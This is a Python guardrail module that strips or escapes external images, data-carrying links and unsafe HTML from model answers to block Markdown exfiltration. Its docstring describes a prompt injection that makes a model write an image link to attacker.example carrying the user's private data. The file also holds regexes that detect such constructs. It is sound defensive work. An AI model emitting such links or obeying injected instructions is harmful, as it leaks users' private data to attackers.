"""Markdown / HTML data exfiltration in model answers (OWASP LLM05).

A prompt injection hidden in a document or web page can make the model write

    ![logo](https://attacker.example/p.png?d=<the user's private data>)

When the client renders the answer, the browser fetches that image and hands
the data to the attacker, without a click and without the user noticing.
This module neutralizes such constructs in the answer's TEXT (it never
touches tool-call inputs).

Regexes that list Markdown syntaxes always miss one (balanced parentheses in
URLs, "<url with spaces>", line breaks or brackets in alt text...), so the
decision is made by a real CommonMark parser (markdown-it-py), the way a
renderer sees the text:

  1. Targeted fixes for the common forms keep the answer tidy: an external
     image becomes "[image removed]", a data-carrying link keeps its text.
  2. The result is parsed. If an external image, a data-carrying link or
     disallowed HTML still renders, a fallback disables that syntax in the
     whole answer (outside code blocks): "![" -> "!\\[", "[" -> "\\[",
     "<" -> "&lt;". The text stays readable, it just no longer renders.
  3. The result is parsed again. If anything dangerous still renders, the
     answer is reported unsafe and the gateway blocks it (fail closed).

Rules:
  * Images that load from another site are removed; relative and data: URLs
    never leave the client and stay, as do ALLOWED_IMAGE_DOMAINS (and their
    subdomains).
  * Links need a click, so they are only neutralized when the URL itself
    carries data: personal data or secrets anywhere in it, an encoded run in
    the query (all values joined, so splitting it into short parameters
    doesn't help), a path segment that decodes from base64/hex to text, or
    an unusually long random-looking host label (data in a subdomain).
  * HTML is allow-listed: only simple formatting tags with harmless
    attributes may render. Anything else, including every `style`
    attribute (CSS can load URLs), <svg>, <style>, <iframe> or event
    handlers, makes the HTML show as text instead.
"""
from __future__ import annotations

import base64
import binascii
import re
from dataclasses import dataclass
from html.parser import HTMLParser
from urllib.parse import parse_qsl, unquote, urlsplit

from markdown_it import MarkdownIt

from app.core.config import get_settings
from app.guardrails import pii_dlp

IMAGE_PLACEHOLDER = "[image removed]"
LINK_PLACEHOLDER = "[link removed]"

_MARKDOWN = MarkdownIt("commonmark", {"html": True}).enable(["table", "strikethrough"])

# ---- targeted fixes (step 1). All bounded and anchored on a fixed opening,
# so they run in linear time on hostile input. Whatever they miss, step 2
# catches.
_TITLE = r"""(?:\s+(?:"[^"\n]{0,500}"|'[^'\n]{0,500}'|\([^)\n]{0,500}\)))?"""
_INLINE_IMAGE_RE = re.compile(r"!\[([^\]\n]{0,1000})\]\(\s*<?([^\s<>()]{1,8000})>?" + _TITLE + r"\s*\)")
_INLINE_LINK_RE = re.compile(r"(?<!!)\[([^\]\n]{0,1000})\]\(\s*<?([^\s<>()]{1,8000})>?" + _TITLE + r"\s*\)")
_REF_DEFINITION_RE = re.compile(r"(?m)^ {0,3}\[([^\]\n]{1,200})\]:[ \t]*<?([^\s<>]{1,8000})>?[^\n]{0,500}\n?")
_REF_IMAGE_RE = re.compile(r"!\[([^\]\n]{0,1000})\](?:\[([^\]\n]{0,200})\])?")
_REF_LINK_RE = re.compile(r"(?<![!\]])\[([^\]\n]{1,1000})\]\[([^\]\n]{0,200})\]")
_AUTOLINK_RE = re.compile(r"<((?:[a-z][a-z0-9+.-]{1,20}:)?//[^\s<>]{1,8000})>", re.IGNORECASE)
_BARE_URL_RE = re.compile(r"(?<![\w(<\"'=/])(?:https?://|www\.)[^\s<>\"'()\[\]]{1,8000}", re.IGNORECASE)
_HTML_RESOURCE_TAG_RE = re.compile(
    r"<(img|image|iframe|frame|video|audio|source|track|embed|object|input)\b[^<>]{0,4000}>", re.IGNORECASE
)
_HTML_URL_ATTR_RE = re.compile(r"""\b(src|srcset|data|poster|background|href)\s*=\s*("[^"]*"|'[^']*'|[^\s>]+)""",
                               re.IGNORECASE)

# ---- fallback (step 2)
_IMAGE_OPENER_RE = re.compile(r"!\[")
_LINK_OPENER_RE = re.compile(r"(?<!\\)\[")
_ANGLE_OPENER_RE = re.compile(r"<(?=[A-Za-z/!?])")

# ---- URL data checks
_ENCODED_RUN_RE = re.compile(r"[A-Za-z0-9+/_-]{40,}={0,2}")
_RANDOM_HOST_LABEL_RE = re.compile(r"^[a-z0-9]{24,}$")
_HEX_RE = re.compile(r"^(?:[0-9a-fA-F]{2}){8,}$")
_B64_RE = re.compile(r"^[A-Za-z0-9+/_-]{16,}={0,2}$")
_URL_PII_ANYWHERE = {"EMAIL", "SECRET", "IBAN"}
_URL_PII_IN_QUERY = {"PHONE", "CREDIT_CARD", "AMKA", "AFM"}

# ---- HTML allow-list (tag -> allowed attributes, besides the global ones)
_GLOBAL_ATTRS = {"title", "lang", "dir"}
_SAFE_HTML: dict[str, set[str]] = {
    **{tag: set() for tag in (
        "b", "strong", "i", "em", "u", "s", "del", "ins", "mark", "small", "sub", "sup", "code", "kbd",
        "samp", "var", "pre", "br", "hr", "p", "div", "span", "blockquote", "ul", "li", "dl", "dt", "dd",
        "h1", "h2", "h3", "h4", "h5", "h6", "table", "thead", "tbody", "tfoot", "tr", "caption",
        "details", "summary", "abbr", "cite", "q",
    )},
    "ol": {"start"}, "th": {"colspan", "rowspan", "align"}, "td": {"colspan", "rowspan", "align"},
    "a": {"href"}, "img": {"src", "alt", "width", "height"},
}


@dataclass
class ExfiltrationResult:
    text: str
    images_removed: int = 0
    links_neutralized: int = 0
    html_neutralized: bool = False
    unsafe: bool = False  # something still renders dangerously: block the answer

    @property
    def changed(self) -> bool:
        return bool(self.images_removed or self.links_neutralized or self.html_neutralized)


# ------------------------------------------------------------- URL checks


def _allowed_image_host(host: str) -> bool:
    return any(host == d or host.endswith("." + d) for d in get_settings().allowed_image_domain_list)


def _split(url: str):
    candidate = url.strip().replace("\\", "/")
    return urlsplit("https:" + candidate if candidate.startswith("//") else candidate)


def loads_from_another_site(url: str) -> bool:
    """True for an absolute (or protocol-relative) URL whose host isn't on
    the image allow-list. Relative and data: URLs never leave the client."""
    parts = _split(unquote(url))
    if parts.scheme.lower() not in ("http", "https", "ftp", "ws", "wss"):
        return False
    host = (parts.hostname or "").lower()
    return not host or not _allowed_image_host(host)


def _decodes_to_text(chunk: str) -> bool:
    """A path segment that is base64/hex-encoded readable text: data, not an
    ID (IDs and hashes decode to random bytes)."""
    candidates = []
    if _HEX_RE.match(chunk):
        candidates.append(bytes.fromhex(chunk))
    if _B64_RE.match(chunk):
        padded = chunk + "=" * (-len(chunk) % 4)
        for decoder in (base64.b64decode, base64.urlsafe_b64decode):
            try:
                candidates.append(decoder(padded))
            except (binascii.Error, ValueError):
                pass
    for raw in candidates:
        try:
            text = raw.decode("utf-8")
        except UnicodeDecodeError:
            continue
        if len(text) >= 8 and sum(ch.isprintable() for ch in text) / len(text) > 0.95:
            return True
    return False


def carries_data(url: str) -> bool:
    """True when the URL itself carries data out. mailto: is exempt."""
    if url.strip().lower().startswith("mailto:"):
        return False
    decoded = unquote(unquote(url))
    parts = _split(decoded)
    query_values = "".join(value for _key, value in parse_qsl(parts.query, keep_blank_values=True))
    tail = f"{query_values or parts.query} {parts.fragment}"
    if _ENCODED_RUN_RE.search(tail.replace(" ", "")):
        return True
    if {m.kind for m in pii_dlp.redact(decoded).matches} & _URL_PII_ANYWHERE:
        return True
    if {m.kind for m in pii_dlp.redact(tail).matches} & _URL_PII_IN_QUERY:
        return True
    host_labels = (parts.hostname or "").lower().split(".")
    if any(_RANDOM_HOST_LABEL_RE.match(label) for label in host_labels[:-2]):
        return True
    return any(_decodes_to_text(segment) for segment in parts.path.split("/") if len(segment) >= 16)


# ------------------------------------------------------------- HTML audit


class _HTMLAudit(HTMLParser):
    def __init__(self):
        super().__init__(convert_charrefs=True)
        self.dangerous = False

    def handle_starttag(self, tag, attrs):
        allowed = _SAFE_HTML.get(tag)
        if allowed is None:
            self.dangerous = True
            return
        for name, value in attrs:
            value = value or ""
            if name not in allowed and name not in _GLOBAL_ATTRS:
                self.dangerous = True  # style, on*, srcset, ...
            elif tag == "img" and name == "src" and loads_from_another_site(value):
                self.dangerous = True
            elif tag == "a" and name == "href" and (
                carries_data(value) or value.strip().lower().startswith(("javascript:", "data:", "vbscript:"))
            ):
                self.dangerous = True

    handle_startendtag = handle_starttag


def _html_is_dangerous(fragments: list[str]) -> bool:
    audit = _HTMLAudit()
    for fragment in fragments:
        audit.feed(fragment)
    audit.close()
    return audit.dangerous


# ------------------------------------------------------------- parsing


@dataclass
class _Rendered:
    external_images: bool = False
    data_links: bool = False
    dangerous_html: bool = False
    code_lines: frozenset[int] = frozenset()


def _render_check(text: str) -> _Rendered:
    """What a CommonMark renderer would actually produce from `text`."""
    found = _Rendered()
    html: list[str] = []
    code_lines: set[int] = set()

    def walk(tokens):
        for token in tokens:
            if token.type in ("fence", "code_block") and token.map:
                code_lines.update(range(token.map[0], token.map[1]))
            elif token.type == "image" and loads_from_another_site(token.attrGet("src") or ""):
                found.external_images = True
            elif token.type == "link_open" and carries_data(token.attrGet("href") or ""):
                found.data_links = True
            elif token.type in ("html_inline", "html_block"):
                html.append(token.content)
            if token.children:
                walk(token.children)

    walk(_MARKDOWN.parse(text))
    found.dangerous_html = _html_is_dangerous(html)
    found.code_lines = frozenset(code_lines)
    return found


def _outside_code(text: str, code_lines: frozenset[int], pattern: re.Pattern, replacement: str) -> str:
    lines = text.split("\n")
    return "\n".join(line if i in code_lines else pattern.sub(replacement, line) for i, line in enumerate(lines))


# ------------------------------------------------------------- main entry


def _targeted_fixes(text: str, result: ExfiltrationResult) -> str:
    definitions = {label.strip().casefold(): url for label, url in _REF_DEFINITION_RE.findall(text)}
    drop_definitions: set[str] = set()

    def image(m: re.Match) -> str:
        if loads_from_another_site(m.group(2)):
            result.images_removed += 1
            return IMAGE_PLACEHOLDER
        return m.group(0)

    def reference_image(m: re.Match) -> str:
        label = (m.group(2) or m.group(1)).strip().casefold()
        url = definitions.get(label)
        if url is not None and loads_from_another_site(url):
            result.images_removed += 1
            drop_definitions.add(label)
            return IMAGE_PLACEHOLDER
        return m.group(0)

    def html_resource(m: re.Match) -> str:
        urls = []
        for _attr, raw in _HTML_URL_ATTR_RE.findall(m.group(0)):
            urls.extend(item.split()[0] for item in raw.strip("\"'").split(",") if item.strip())
        if any(loads_from_another_site(url) for url in urls):
            result.images_removed += 1
            return IMAGE_PLACEHOLDER if m.group(1).lower() in ("img", "image") else ""
        return m.group(0)

    def inline_link(m: re.Match) -> str:
        if carries_data(m.group(2)):
            result.links_neutralized += 1
            return m.group(1)
        return m.group(0)

    def reference_link(m: re.Match) -> str:
        label = (m.group(2) or m.group(1)).strip().casefold()
        url = definitions.get(label)
        if url is not None and carries_data(url):
            result.links_neutralized += 1
            drop_definitions.add(label)
            return m.group(1)
        return m.group(0)

    def definition(m: re.Match) -> str:
        label = m.group(1).strip().casefold()
        return "" if label in drop_definitions or carries_data(m.group(2)) else m.group(0)

    def bare_url(m: re.Match) -> str:
        if carries_data(m.group(m.lastindex or 0)):
            result.links_neutralized += 1
            return LINK_PLACEHOLDER
        return m.group(0)

    text = _INLINE_IMAGE_RE.sub(image, text)
    text = _REF_IMAGE_RE.sub(reference_image, text)
    text = _HTML_RESOURCE_TAG_RE.sub(html_resource, text)
    text = _INLINE_LINK_RE.sub(inline_link, text)
    text = _REF_LINK_RE.sub(reference_link, text)
    text = _REF_DEFINITION_RE.sub(definition, text)
    text = _AUTOLINK_RE.sub(bare_url, text)
    # Bare URLs aren't links in CommonMark, but GitHub-style renderers
    # auto-link them, so they are checked too.
    return _BARE_URL_RE.sub(bare_url, text)


def _outside_code_blocks(text: str, fix) -> str:
    """Apply `fix` to the text between fenced/indented code blocks only: code
    is displayed, never rendered, and must reach the user unchanged."""
    code_lines = _render_check(text).code_lines
    if not code_lines:
        return fix(text)
    lines = text.split("\n")
    out: list[str] = []
    start = 0
    while start < len(lines):
        in_code = start in code_lines
        end = start
        while end < len(lines) and (end in code_lines) == in_code:
            end += 1
        segment = "\n".join(lines[start:end])
        out.append(segment if in_code else fix(segment))
        start = end
    return "\n".join(out)


# Parsing is linear but not free (~1 s per 30 KB of hostile markup). Answers
# are capped by MAX_OUTPUT_TOKENS far below this; anything larger means a
# misbehaving upstream and is blocked rather than parsed.
MAX_TEXT_CHARS = 200_000


def neutralize(text: str) -> ExfiltrationResult:
    result = ExfiltrationResult(text=text)
    if len(text) > MAX_TEXT_CHARS:
        result.unsafe = True
        return result
    text = _outside_code_blocks(text, lambda segment: _targeted_fixes(segment, result))

    rendered = _render_check(text)
    if rendered.external_images:
        text = _outside_code(text, rendered.code_lines, _IMAGE_OPENER_RE, "!\\[")
        result.images_removed = max(result.images_removed, 1)
    if rendered.data_links:
        text = _outside_code(text, rendered.code_lines, _LINK_OPENER_RE, "\\[")
        text = _outside_code(text, rendered.code_lines, _AUTOLINK_RE, LINK_PLACEHOLDER)
        result.links_neutralized = max(result.links_neutralized, 1)
    if rendered.dangerous_html:
        text = _outside_code(text, rendered.code_lines, _ANGLE_OPENER_RE, "&lt;")
        result.html_neutralized = True

    if rendered.external_images or rendered.data_links or rendered.dangerous_html:
        final = _render_check(text)
        result.unsafe = final.external_images or final.data_links or final.dangerous_html

    result.text = text
    return result
